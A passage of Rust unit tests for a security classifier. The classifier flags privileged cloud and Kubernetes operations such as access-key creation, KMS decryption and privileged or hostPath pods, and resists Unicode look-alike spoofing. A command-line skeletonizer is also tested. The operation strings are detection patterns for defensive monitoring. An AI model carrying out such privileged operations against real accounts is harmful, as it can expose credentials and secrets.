            assert!(is_privileged_operation(None, &slashed));
        }
        for &k8s in &[
            "pods/create:privileged",
            "pods.create:hostPath",
            "create pods:foo:privileged.",
        ] {
            assert!(is_privileged_operation_ascii(k8s));
            assert!(is_privileged_operation(None, k8s));
        }
        for &benign in &[
            "GetObject",
            "s3:GetObject",
            "ListBuckets",
            "AssumeRoleWithWebIdentity",
            "AssumeRoleWithSAML",
            "pods/create",
            "k8s:pods/create:privileged",
            "\u{212A}ms:Decrypt",
            "\u{00A0}CreateAccessKey",
        ] {
            assert!(
                !is_privileged_operation_ascii(benign),
                "expected '{benign}' to be non-privileged under ASCII classifier"
            );
        }
        assert!(is_privileged_operation_ascii("KMS:Decrypt"));
        assert!(is_privileged_operation_ascii("  iam:CreateAccessKey.  "));
    }

    #[test]
    fn skeletonize_cmdline_never_splits_multibyte_chars_after_a_dash() {
        // The 36-byte GUID window after a `-` used to be sliced by byte offset, so any multibyte
        // character straddling its end panicked. Sweep every alignment for 2/3/4-byte chars.
        for ch in ["é", "漢", "🔥"] {
            for pad in 0..48usize {
                let tok = format!("run-{}{ch}{}", "z".repeat(pad), "b".repeat(48));
                assert_eq!(skeletonize_cmdline(&tok), tok);
                let all_wide = format!("x-{}{}", "z".repeat(pad), ch.repeat(40));
                assert!(skeletonize_cmdline(&all_wide).starts_with("x-"));
            }
        }
        // Volatile tokens next to non-ASCII text still collapse.
        assert_eq!(
            skeletonize_cmdline("é-550e8400-e29b-41d4-a716-446655440000"),
            "é-<GUID>"
        );
        assert_eq!(skeletonize_cmdline("é-0a1b2c3d4e"), "é-<HEX>");
        assert_eq!(skeletonize_cmdline("é_20261223é"), "é_<NUM>é");
    }
}
